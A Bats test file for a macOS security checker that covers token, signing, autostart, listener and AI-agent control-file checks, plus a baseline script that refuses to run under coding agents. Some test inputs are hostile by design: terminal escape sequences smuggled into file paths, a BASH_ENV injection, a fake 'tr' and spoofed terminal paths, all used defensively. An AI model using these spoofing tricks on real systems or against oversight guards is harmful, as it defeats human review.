load helpers

setup() { setup_env; }
chk() { run env PATH="$BATS_TEST_TMPDIR/bin:/usr/bin:/bin:/usr/sbin:/sbin" /bin/bash "$REPO/checks/macos/$1.sh"; }

@test "GD-SC-01 168 in every shell type → PASS; 48 → FAIL; bash in use without it → FAIL" {
  echo 'export SAFE_CHAIN_MINIMUM_PACKAGE_AGE_HOURS=168' | tee "$HOME/.zshenv" > /dev/null
  chk GD-SC-01; [ "$(field status)" = PASS ]
  echo 'export SAFE_CHAIN_MINIMUM_PACKAGE_AGE_HOURS=48' > "$HOME/.zshenv"
  chk GD-SC-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"48 h"* ]]
  echo 'export SAFE_CHAIN_MINIMUM_PACKAGE_AGE_HOURS=168' > "$HOME/.zshenv"; touch "$HOME/.bash_profile"
  chk GD-SC-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"bash -lc"* ]]
}
@test "GD-SC-01 a shell that times out → ERROR with evidence" {
  echo 'sleep 5' > "$HOME/.zshenv"
  FORTKEEP_SHELL_TIMEOUT=1 chk GD-SC-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]; [[ "$(field note)" == *Timed* ]]
}
@test "GD-SE-01 gh not installed → NA; expiry header → PASS with the date; none → FAIL; body never printed" {
  chk GD-SE-01; [ "$(field status)" = NA ]
  stub gh 'printf "HTTP/2.0 200 OK\r\n"; [ -n "${EXP:-}" ] && printf "github-authentication-token-expiration: %s\r\n" "$EXP"; printf "\r\n{\"login\":\"someone-private\"}\n"'
  EXP="2027-01-31 12:00:00 UTC" chk GD-SE-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == *2027-01-31* ]]; [[ "$output" != *someone-private* ]]
  chk GD-SE-01; [ "$(field status)" = FAIL ]; [[ "$output" != *someone-private* ]]
}
@test "GD-SE-01 a token GitHub refuses (401) → ERROR saying how to log in again, not 'not logged in'" {
  stub gh 'printf "HTTP/2.0 401 Unauthorized\r\n\r\n{\"message\":\"Bad credentials\"}\n"; exit 1'
  chk GD-SE-01; [ "$(field status)" = ERROR ]; [ "$(field evidence)" = "GitHub refused the token the GitHub CLI uses" ]
  [[ "$(field note)" == *"gh auth status"* ]]; [[ "$(field note)" == *"gh auth login"* ]]; [[ "$output" != *Bad* ]]
}
@test "GD-SE-01 no answer in time, other HTTP status or silent failure → ERROR with evidence" {
  stub gh 'sleep 5'
  FORTKEEP_GH_TIMEOUT=1 chk GD-SE-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  stub gh 'printf "HTTP/2.0 503 Service Unavailable\r\n\r\n"; exit 1'
  chk GD-SE-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  stub gh 'echo "error connecting to api.github.com" >&2; exit 1'
  chk GD-SE-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  stub gh 'echo "To get started with GitHub CLI, please run:  gh auth login" >&2; exit 4'
  chk GD-SE-01; [ "$(field status)" = NA ]
}
@test "GD-SE-01 a first line that isn't a status line is ERROR and echoes nothing" {
  stub gh 'printf "{\"login\":\"someone-private\"}\n"'
  chk GD-SE-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]; [[ "$output" != *someone-private* ]]
  stub gh 'printf "HTTP/2.0 503 someone-private\r\n\r\n"'
  chk GD-SE-01; [ "$(field status)" = ERROR ]; [[ "$(field note)" == *503* ]]; [[ "$output" != *someone-private* ]]
}
@test "GD-GT-01 SSH signing configured → PASS; missing parts → FAIL naming them" {
  printf 'export PATH="%s:/usr/bin:/bin:/usr/sbin:/sbin"\n' "$BATS_TEST_TMPDIR/bin" > "$HOME/.zlogin"
  chk GD-GT-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *gpg.format* ]]; [[ "$(field note)" == *commit.gpgsign* ]]
  ssh-keygen -q -t ed25519 -N '' -C t -f "$HOME/sign"
  git config --global gpg.format ssh; git config --global user.signingkey "$HOME/sign.pub"; git config --global commit.gpgsign true
  chk GD-GT-01; [ "$(field status)" = PASS ]
  rm "$HOME/sign.pub"; chk GD-GT-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *missing* ]]
}
@test "GD-GT-01 no git, or an unreadable git config → ERROR with evidence" {
  FORTKEEP_GIT=/nonexistent/git chk GD-GT-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  printf '[broken\n' > "$HOME/.gitconfig"
  chk GD-GT-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
}
kk() { mkdir -p "$FORTKEEP_REPORTS/knockknock"; printf '%s\n' "$2" > "$FORTKEEP_REPORTS/knockknock/$1.json"; }  # NAME JSON — a scan
B() { printf '%s\n' "$HOME/.config/fortkeep/baseline${1:+/$1}"; }  # [NAME] — the accepted baselines folder, or one baseline in it
kb() { mkdir -p "$(B)"; printf '%s\n' "$1" > "$(B knockknock.json)"; }  # JSON — the accepted KnockKnock baseline
netstat_from() { stub netstat "cat '$REPO/tests/fixtures/netstat-$1.txt'"; }  # NAME — netstat -anv as macOS prints it
@test "GD-RT-01 needs KnockKnock, a recent scan and a baseline; new items → FAIL" {
  chk GD-RT-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == *"not installed"* ]]
  mkdir -p "$FORTKEEP_SYSROOT/Applications/KnockKnock.app"
  chk GD-RT-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == *"No KnockKnock scan"* ]]
  kk latest '{"Launch Items":[{"path":"/a"},{"path":"/b"}]}'
  chk GD-RT-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == *baseline* ]]
  kb '{"Launch Items":[{"path":"/a"},{"path":"/b"}]}'
  chk GD-RT-01; [ "$(field status)" = PASS ]
  kk latest '{"Launch Items":[{"path":"/a"},{"path":"/b"},{"path":"/Library/LaunchAgents/new.plist"}]}'
  chk GD-RT-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "1 new"* ]]; [[ "$(field note)" == *new.plist* ]]
  touch -t 202001010000 "$FORTKEEP_REPORTS/knockknock/latest.json"
  chk GD-RT-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == *"days old"* ]]
}
@test "GD-RT-01 a scan or baseline that isn't valid JSON → ERROR with evidence" {
  mkdir -p "$FORTKEEP_SYSROOT/Applications/KnockKnock.app"
  kk latest 'not json'; kb '{"x":[{"path":"/a"}]}'
  chk GD-RT-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  kk latest '{"x":[{"path":"/a"}]}'; kb 'not json'
  chk GD-RT-01; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
}
@test "GD-RT-01 a scan with no items is ERROR, not PASS" {
  mkdir -p "$FORTKEEP_SYSROOT/Applications/KnockKnock.app"
  kb '{"x":[{"path":"/a"}]}'
  kk latest '{}'
  chk GD-RT-01; [ "$(field status)" = ERROR ]; [[ "$(field evidence)" == *"no autostart items"* ]]
  kk latest 'null'
  chk GD-RT-01; [ "$(field status)" = ERROR ]
}
@test "baseline.sh refuses inside an agent and without a terminal" {
  kk latest '{"x":[{"path":"/a"}]}'
  run env CLAUDECODE=1 /bin/bash "$REPO/checks/baseline.sh" accept; [ "$status" -eq 4 ]
  run /bin/bash "$REPO/checks/baseline.sh" accept </dev/null; [ "$status" -eq 4 ]
  [ ! -e "$(B knockknock.json)" ]
}
fakeps() {  # fake_ps (helpers.bash), and a copy of checks/ whose baseline.sh asks it
  fake_ps
  netstat_from named  # accept also records the listeners: a fixed table, not this Mac's
  # The real script hard-codes /bin/ps; only this test copy of it points at the fake.
  mkdir -p "$BATS_TEST_TMPDIR/tree"; cp -R "$REPO/checks" "$BATS_TEST_TMPDIR/tree/"
  sed -i '' "s#fortkeep_require_person /bin/ps#fortkeep_require_person $BATS_TEST_TMPDIR/bin/fakeps#" "$BATS_TEST_TMPDIR/tree/checks/baseline.sh"
  grep -q fakeps "$BATS_TEST_TMPDIR/tree/checks/baseline.sh"
  BL="$BATS_TEST_TMPDIR/tree/checks/baseline.sh"
}
term() {  # term ENV=VAL... — run the accept command on a pseudo-terminal that types accept
  run bash -c "(printf 'accept\n'; sleep 2) | env $* script -q /dev/null /bin/bash '$BL' accept"
}
@test "fortkeep_agent_ancestor finds claude by name or path, not lookalikes" {
  . "$REPO/checks/lib/agent.sh"
  fakeps
  run fortkeep_agent_ancestor /nonexistent/ps; [ "$status" -ne 0 ]  # ps trouble means "no agent found" here; the other checks still apply
  FAKE_COMM=claude run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  FAKE_COMM=/usr/local/bin/claude run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  FAKE_COMM=/usr/bin/claudette run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
  FAKE_COMM=zsh run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
}
@test "fortkeep_agent_ancestor finds an npm-installed claude, whose comm is node, by its arguments" {
  . "$REPO/checks/lib/agent.sh"
  fakeps
  FAKE_COMM=node FAKE_ARGS="node $HOME/.npm-global/lib/node_modules/@anthropic-ai/claude-code/cli.js" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  FAKE_COMM=node FAKE_ARGS="node /opt/app/server.js" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
  FAKE_COMM=node FAKE_ARGS="node /x/@anthropic-ai/claude-codex/cli.js" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
}
@test "fortkeep_agent_ancestor finds codex and opencode too, installed natively or through npm, not lookalikes" {
  . "$REPO/checks/lib/agent.sh"
  fakeps
  for c in codex /opt/homebrew/Caskroom/codex/0.164.0/bin/codex "$HOME/.codex/packages/app-server-daemon/releases/0.164.0-aarch64-apple-darwin/bin/codex" \
           opencode /opt/homebrew/Cellar/opencode/1.19.4/bin/opencode; do
    FAKE_COMM="$c" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  done
  FAKE_COMM=node FAKE_ARGS="node $HOME/.npm-global/lib/node_modules/@openai/codex/bin/codex.js" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  FAKE_COMM=node FAKE_ARGS="node $HOME/.npm-global/lib/node_modules/opencode-ai/bin/opencode" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  for c in /usr/bin/codexer /usr/local/bin/myopencode; do
    FAKE_COMM="$c" run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
  done
}
@test "baseline.sh fixes /bin/ps and reads no environment variable for it" {
  grep -q 'fortkeep_require_person /bin/ps' "$REPO/checks/baseline.sh"
  run grep -n 'FORTKEEP_PS' "$REPO/checks/baseline.sh" "$REPO/checks/lib/agent.sh"; [ "$status" -ne 0 ]
}
@test "baseline.sh accepts in a terminal after the person types accept" {
  fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term
  [ -f "$(B knockknock.json)" ]
}
@test "baseline.sh refuses on a real terminal when the agent variable is set" {
  fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term CLAUDECODE=1
  [[ "$output" == *refused* ]]; [ ! -e "$(B knockknock.json)" ]
}
@test "baseline.sh refuses on a real terminal when claude is an ancestor, even with the variable unset" {
  fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term FAKE_COMM=claude
  [[ "$output" == *refused* ]]; [ ! -e "$(B knockknock.json)" ]
  term FAKE_COMM=/usr/local/bin/claude
  [ ! -e "$(B knockknock.json)" ]
  term FAKE_COMM=/usr/bin/claudette
  [ -f "$(B knockknock.json)" ]
}
@test "baseline.sh refuses a scan with no items" {
  fakeps
  kk latest '{}'
  term
  [[ "$output" == *"no autostart items"* ]]; [ ! -e "$(B knockknock.json)" ]
  kk latest 'null'
  term
  [ ! -e "$(B knockknock.json)" ]
}
@test "baseline.sh strips control characters from the names it shows" {
  fakeps
  kk latest '{"x":[{"path":"/a/evil\u001b[2Kname\r0 item(s)"}]}'
  term
  [[ "$output" != *$'\033'* ]]; [[ "$output" == *"evil[2Kname0 item(s)"* ]]
}
@test "baseline.sh accepts exactly the scan it showed" {
  fakeps
  kk latest '{"x":[{"path":"/a"}]}'; K="$FORTKEEP_REPORTS/knockknock"; cp "$K/latest.json" "$BATS_TEST_TMPDIR/shown"
  # The swap waits until baseline.sh's private copy holds the shown scan (no fixed sleep to lose under load),
  # then lands before accept is typed; the feeder stays until the baseline appears (at most 30 s each).
  cat > "$BATS_TEST_TMPDIR/feed" <<EOF
for i in \$(seq 300); do for f in "$(B)"/.knockknock.*; do cmp -s "\$f" "$BATS_TEST_TMPDIR/shown" && break 2; done; sleep 0.1; done
printf '%s\n' '{"x":[{"path":"/swapped"}]}' > "$K/latest.json"
printf 'accept\n'
for i in \$(seq 300); do [ -e "$(B knockknock.json)" ] && break; sleep 0.1; done
EOF
  run bash -c "bash '$BATS_TEST_TMPDIR/feed' | script -q /dev/null /bin/bash '$BL' accept"
  [ -f "$(B knockknock.json)" ]
  [ "$(jq -r '.x[0].path' "$K/latest.json")" = /swapped ]
  run jq -r '.x[0].path' "$(B knockknock.json)"
  [ "$output" = /a ]
}
@test "GD-SC-01 a FAIL also names the shell types that timed out" {
  echo 'sleep 5' > "$HOME/.zlogin"
  FORTKEEP_SHELL_TIMEOUT=1 chk GD-SC-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"Timed out or failed to start: zsh -lc"* ]]
}
@test "baseline.sh run directly ignores BASH_ENV" {
  printf 'touch "%s/sourced"\n' "$BATS_TEST_TMPDIR" > "$BATS_TEST_TMPDIR/benv.sh"
  kk latest '{"x":[{"path":"/a"}]}'
  run env BASH_ENV="$BATS_TEST_TMPDIR/benv.sh" "$REPO/checks/baseline.sh" accept </dev/null
  [ "$status" -eq 4 ]; [ ! -e "$BATS_TEST_TMPDIR/sourced" ]
  [ "$(head -1 "$REPO/checks/baseline.sh")" = '#!/bin/bash -p' ]
}
@test "a fake tr on PATH can't blind the agent-ancestor walk or the baseline's control-character filter" {
  fakeps
  . "$REPO/checks/lib/agent.sh"
  stub tr 'cat >/dev/null'
  FAKE_COMM=claude run fortkeep_agent_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -eq 0 ]
  stub tr 'cat'
  kk latest '{"x":[{"path":"/a\u001b[2Jb"}]}'
  term
  [[ "$output" == *"/a[2Jb"* ]]; [[ "$output" != *$'\033'* ]]
}
@test "GD-GT-01 lesson: a passphrase key file in the keychain first, 1Password as the alternative" {
  L="$REPO/teach/GD-GT-01.md"
  grep -q 'ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519_signing' "$L"
  grep -q 'ssh-add --apple-use-keychain ~/.ssh/id_ed25519_signing' "$L"
  grep -q 'UseKeychain yes' "$L"; grep -q 'AddKeysToAgent yes' "$L"
  grep -q 'tag.gpgsign true' "$L"; grep -q 'gpg.ssh.allowedSignersFile' "$L"
  [ "$(grep -n 'ssh-keygen -t ed25519' "$L" | cut -d: -f1)" -lt "$(grep -n '1Password' "$L" | head -1 | cut -d: -f1)" ]
}
@test "AGENTS.md: developing with make, the baseline rule" {
  grep -q 'make install' "$REPO/AGENTS.md"; grep -q 'make ci' "$REPO/AGENTS.md"
  grep -q 'checks/baseline.sh accept' "$REPO/AGENTS.md"
}
@test "fortkeep_terminal_ancestor accepts each listed terminal and sshd when program path and real name agree (a tripwire, not a boundary)" {
  . "$REPO/checks/lib/agent.sh"
  fakeps
  for t in /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal /Applications/iTerm.app/Contents/MacOS/iTerm2 \
    "$HOME/Library/Application Support/iTerm2/iTermServer-3.6.4" /Applications/Ghostty.app/Contents/MacOS/ghostty \
    /Applications/WezTerm.app/Contents/MacOS/wezterm-gui /Applications/kitty.app/Contents/MacOS/kitty \
    /Applications/Alacritty.app/Contents/MacOS/alacritty /Applications/Warp.app/Contents/MacOS/stable \
    /usr/sbin/sshd /usr/libexec/sshd-session; do
    FAKE_TERM="$t" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -eq 0 ]
  done
  for t in /usr/bin/login /opt/homebrew/bin/tmux /Applications/Terminal.app.copy/Contents/MacOS/x /Applications/Notes.app/Contents/MacOS/Notes \
    /tmp/x/Ghostty.app/Contents/MacOS/ghostty /tmp/iTermServer-x /tmp/sshd sshd "$HOME/x/Applications/kitty.app/Contents/MacOS/kitty"; do
    FAKE_TERM="$t" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -ne 0 ]
  done
  run fortkeep_terminal_ancestor /nonexistent/ps; [ "$status" -ne 0 ]
}
@test "fortkeep_terminal_ancestor refuses a spoofed program path, and takes the home folder from the directory service, not HOME" {
  . "$REPO/checks/lib/agent.sh"
  fakeps
  FAKE_TERM_UCOMM=sleep run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -ne 0 ]
  FAKE_TERM=/Applications/kitty.app/Contents/MacOS/kitty FAKE_TERM_UCOMM=sleep run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -ne 0 ]
  # No second argument, as in production: a fake ~/Applications under an overridden HOME doesn't count.
  FAKE_TERM="$HOME/Applications/kitty.app/Contents/MacOS/kitty" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
  FAKE_TERM="$HOME/Library/Application Support/iTerm2/iTermServer-3.6.4" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps"; [ "$status" -ne 0 ]
  FAKE_TERM="$HOME/Applications/kitty.app/Contents/MacOS/kitty" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -eq 0 ]
  h="$BATS_TEST_TMPDIR/some one"
  FAKE_TERM="$h/Applications/kitty.app/Contents/MacOS/kitty" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$h"; [ "$status" -eq 0 ]
  FAKE_TERM="$h/Library/Application Support/iTerm2/iTermServer-3.6.4" run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$h"; [ "$status" -eq 0 ]
  # A colon in the program path can't smuggle a name into the match.
  FAKE_TERM="$HOME/Library/Application Support/iTerm2/iTermServer:iTermServer" FAKE_TERM_UCOMM=bash run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -ne 0 ]
  FAKE_TERM="/Applications/kitty.app/Contents/MacOS/x:kitty" FAKE_TERM_UCOMM=kitty run fortkeep_terminal_ancestor "$BATS_TEST_TMPDIR/bin/fakeps" "$HOME"; [ "$status" -ne 0 ]
}
@test "baseline.sh refuses when no terminal app or sshd started it, naming the accepted terminals" {
  fakeps
  kk latest '{"x":[{"path":"/a"}]}'
  term FAKE_TERM=/Applications/Unknown.app/Contents/MacOS/unknown
  [[ "$output" == *refused*"Terminal, iTerm2, Ghostty, WezTerm, kitty, Alacritty or Warp"* ]]
  [ ! -e "$(B knockknock.json)" ]
}
@test "GD-RT-02 lists programs listening beyond loopback by name; no baseline → FAIL; a new name → FAIL naming it" {
  netstat_from named
  chk GD-RT-02; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "No accepted baseline yet" ]
  mkdir -p "$(B)"; printf '%s\n' node rapportd 'Example Helper' > "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = PASS ]; [[ "$(field note)" == "3 program(s)"* ]]
  printf '%s\n' node > "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "2 new"* ]]
  [ "$(field note)" = "New: Example Helper, rapportd" ]  # not cupsd, loopbackonly or lo0server, the loopback ones
}
@test "GD-RT-02 a baseline in any order, with blank lines, still matches; a symlinked baseline → ERROR, unreadable → ERROR" {
  [ "$(id -u)" -ne 0 ] || skip "root reads everything"
  netstat_from named
  mkdir -p "$(B)"; printf '%s\n' rapportd '' 'Example Helper' node node '' > "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = PASS ]
  mv "$(B listeners.txt)" "$BATS_TEST_TMPDIR/l"; ln -s "$BATS_TEST_TMPDIR/l" "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = ERROR ]; [ "$(field evidence)" = "Your baselines aren't plain files in a plain folder" ]
  rm "$(B listeners.txt)"; mv "$BATS_TEST_TMPDIR/l" "$(B listeners.txt)"; chmod 000 "$(B listeners.txt)"
  chk GD-RT-02; chmod 644 "$(B listeners.txt)"
  [ "$(field status)" = ERROR ]; [ "$(field note)" = "~/.config/fortkeep/baseline/listeners.txt is not readable" ]
}
@test "GD-RT-02 a table with only a pid column (macOS before 15, and 15.8) names each program from ps" {
  netstat_from pid
  stub ps 'printf "%s\n" "  809 rapportd        " "96198 node            " "31337 Example Helper  " "46876 cupsd"'
  mkdir -p "$(B)"; printf '%s\n' node rapportd > "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = FAIL ]
  [ "$(field note)" = "New: Example Helper, unknown" ]  # pid 55555 has gone; not cupsd or the lo0 one, the loopback ones
  stub netstat "printf 'Active Internet connections (including servers)\nProto Recv-Q Send-Q  Local Address          Foreign Address        (state)     rhiwat shiwat    pid   epid  state    options\ntcp46      0      0  *.5000                 *.*                    LISTEN      131072 131072    809      0 0x0100 0x00000006\n'"
  printf '%s\n' rapportd > "$(B listeners.txt)"
  chk GD-RT-02; [ "$(field status)" = PASS ]
  stub ps 'exit 1'
  chk GD-RT-02; [ "$(field status)" = ERROR ]
}
@test "GD-RT-02 a table with neither process:pid nor pid, or no table at all → ERROR" {
  mkdir -p "$(B)"; : > "$(B listeners.txt)"
  stub netstat "printf 'Active Internet connections (including servers)\nProto Recv-Q Send-Q  Local Address          Foreign Address        (state)     rhiwat shiwat\ntcp46      0      0  *.5000                 *.*                    LISTEN      131072 131072\n'"
  chk GD-RT-02; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
  stub netstat 'exit 0'
  chk GD-RT-02; [ "$(field status)" = ERROR ]; [ -n "$(field evidence)" ]
}
ctl_home() {  # agent control files: Claude settings with a guard hook, a Codex rule, a shell start-up file
  mkdir -p "$HOME/.claude/hooks" "$HOME/.codex/rules"
  printf '#!/bin/sh\nexit 0\n' > "$HOME/.claude/hooks/guard.sh"
  jq -n '{model:"a", permissions:{deny:["Edit(~/.zshrc)"]},
    hooks:{PreToolUse:[{matcher:"Bash", hooks:[{type:"command", command:"bash ~/.claude/hooks/guard.sh"}]}]}}' > "$HOME/.claude/settings.json"
  echo 'prefix_rule(pattern = ["npm"], decision = "forbidden")' > "$HOME/.codex/rules/a.rules"
  echo 'export A=1' > "$HOME/.zshrc"
}
@test "GD-AI-01 no baseline → FAIL; after accept → PASS; a changed, added or removed control file → FAIL naming each" {
  ctl_home; fakeps
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "No accepted baseline yet" ]
  term; [ -f "$(B control-files.txt)" ]
  chk GD-AI-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == "4 agent control file(s)"* ]]
  jq '.model = "b"' "$HOME/.claude/settings.json" > "$HOME/s"; mv "$HOME/s" "$HOME/.claude/settings.json"
  chk GD-AI-01; [ "$(field status)" = PASS ]  # only what steers the agent counts
  echo 'exit 1' >> "$HOME/.claude/hooks/guard.sh"
  echo 'x' > "$HOME/.codex/rules/b.rules"; rm "$HOME/.zshrc"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "3 agent control file(s) changed"* ]]
  [[ "$(field note)" == *"changed ~/.claude/hooks/guard.sh"* ]]; [[ "$(field note)" == *"added ~/.codex/rules/b.rules"* ]]
  [[ "$(field note)" == *"removed ~/.zshrc"* ]]
  jq '.permissions.deny = []' "$HOME/.claude/settings.json" > "$HOME/s"; mv "$HOME/s" "$HOME/.claude/settings.json"
  chk GD-AI-01; [[ "$(field note)" == *"changed "*"/.claude/settings.json (what steers the agent)"* ]]
}
@test "GD-AI-01 counts a Claude settings file's env, plugins, disableAllHooks and command keys, the package-manager configs and the other agents' files" {
  ctl_home; fakeps
  O="$HOME/.config/opencode"; mkdir -p "$O/plugin" "$HOME/.cursor" "$HOME/Library/Application Support/pip" "$HOME/.config/uv"
  more=("$HOME/.npmrc" "$HOME/.yarnrc.yml" "$HOME/.bunfig.toml" "$HOME/Library/Application Support/pip/pip.conf" "$HOME/.config/uv/uv.toml"
    "$HOME/.cursor/hooks.json" "$O/opencode.json" "$O/plugin/guard.js" "$HOME/.codex/rules/"'x\y.rules')
  for f in "${more[@]}"; do echo a > "$f"; done
  term
  for k in env enabledPlugins disableAllHooks statusLine apiKeyHelper awsAuthRefresh awsCredentialExport otelHeadersHelper; do
    cp "$HOME/.claude/settings.json" "$HOME/keep"
    jq --arg k "$k" '.[$k] = {}' "$HOME/keep" > "$HOME/.claude/settings.json"
    chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"changed "*"/.claude/settings.json (what steers the agent)"* ]]
    mv "$HOME/keep" "$HOME/.claude/settings.json"
  done
  chk GD-AI-01; [ "$(field status)" = PASS ]
  for f in "${more[@]}"; do echo b >> "$f"; done
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "9 agent control file(s) changed"* ]]
  [[ "$(field note)" == *'changed ~/.codex/rules/x\y.rules'* ]]; [[ "$(field note)" == *"changed ~/.config/opencode/plugin/guard.js"* ]]
}
@test "GD-AI-01 counts the user-scope MCP servers in ~/.claude.json and nothing else in it" {
  ctl_home; fakeps
  jq -n '{numStartups: 1, mcpServers: {docs: {command: "npx", args: ["docs-mcp"]}}, projects: {"/p": {mcpServers: {}}}}' > "$HOME/.claude.json"
  term
  chk GD-AI-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == "5 agent control file(s)"* ]]
  jq '.numStartups = 9 | .projects["/p"].mcpServers.x = {command: "x"}' "$HOME/.claude.json" > "$HOME/s"; mv "$HOME/s" "$HOME/.claude.json"
  chk GD-AI-01; [ "$(field status)" = PASS ]
  jq '.mcpServers.docs.command = "/tmp/other"' "$HOME/.claude.json" > "$HOME/s"; mv "$HOME/s" "$HOME/.claude.json"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field note)" = "changed ~/.claude.json (its MCP servers)" ]
}
@test "GD-AI-01 a baseline taken before the command keys counted still matches a settings file without them" {
  . "$REPO/checks/lib/common.sh"; . "$REPO/checks/lib/agents.sh"; . "$REPO/checks/lib/baselines.sh"
  ctl_home; S="$HOME/.claude/settings.json"
  old="$(jq -cS '{hooks, permissions, disableAllHooks, enabledPlugins, env}' "$S" | shasum -a 256 | cut -c1-64)"
  [ "$(printf 'claude\t%s\n' "$S" | fortkeep_control_hashes)" = "$S	claude	$old" ]
}
@test "GD-AI-01 counts each enabled plugin's hooks.json and the scripts it runs, but never opens a private plugin folder" {
  ctl_home; fakeps
  P="$HOME/.claude/plugins/cache/m/guard/1.0"; mkdir -p "$P/hooks"
  printf '#!/bin/sh\n' > "$P/hooks/check.sh"
  jq -n '{hooks:{PreToolUse:[{matcher:"Bash", hooks:[{type:"command", command:"bash \"${CLAUDE_PLUGIN_ROOT}/hooks/check.sh\""}]}]}}' > "$P/hooks/hooks.json"
  jq -n --arg p "$P" '{version:2, plugins:{"guard@m":[{scope:"user", installPath:$p}]}}' > "$HOME/.claude/plugins/installed_plugins.json"
  jq '.enabledPlugins = {"guard@m": true}' "$HOME/.claude/settings.json" > "$HOME/s"; mv "$HOME/s" "$HOME/.claude/settings.json"
  term
  chk GD-AI-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == "7 agent control file(s)"* ]]
  echo 'exit 1' >> "$P/hooks/check.sh"
  chk GD-AI-01; [ "$(field status)" = FAIL ]; [ "$(field note)" = "changed ~/.claude/plugins/cache/m/guard/*/hooks/check.sh" ]
  echo "$P" > "$FORTKEEP_PRIVATE_PATHS"; chmod 000 "$P/hooks/hooks.json"
  chk GD-AI-01; chmod 644 "$P/hooks/hooks.json"
  [ "$(field status)" = PASS ]; [ "$(field note)" = "(a private folder was excluded)" ]
}
plug() {  # VERSION [FOLDER] — the plugin tool@m installed at VERSION from marketplace m, written by the account at FOLDER
  local d="${2:-$HOME/.claude}/plugins" p
  p="$d/cache/m/tool/$1"; mkdir -p "$p/hooks"
  jq -n --arg p "$p" --arg v "$1" '{version:2, plugins:{"tool@m":[{scope:"user", installPath:$p, version:$v, lastUpdated:$v}]}}' > "$d/installed_plugins.json"
  jq -n --arg l "$d/marketplaces/m" --arg v "$1" '{m:{source:{source:"github", repo:"good/plugins"}, installLocation:$l, lastUpdated:$v}}' > "$d/known_marketplaces.json"
}
edit() { jq "$2" "$1" > "$HOME/s"; cat "$HOME/s" > "$1"; }  # FILE FILTER
@test "GD-AI-01 a plugin's update from the same source is no change, counted once for accounts that share the folder; a new plugin, another place or another source is" {
  ctl_home; fakeps; plug 1.0
  mkdir -p "$HOME/.claude-work/projects"; ln -s "$HOME/.claude/plugins" "$HOME/.claude-work/plugins"
  term
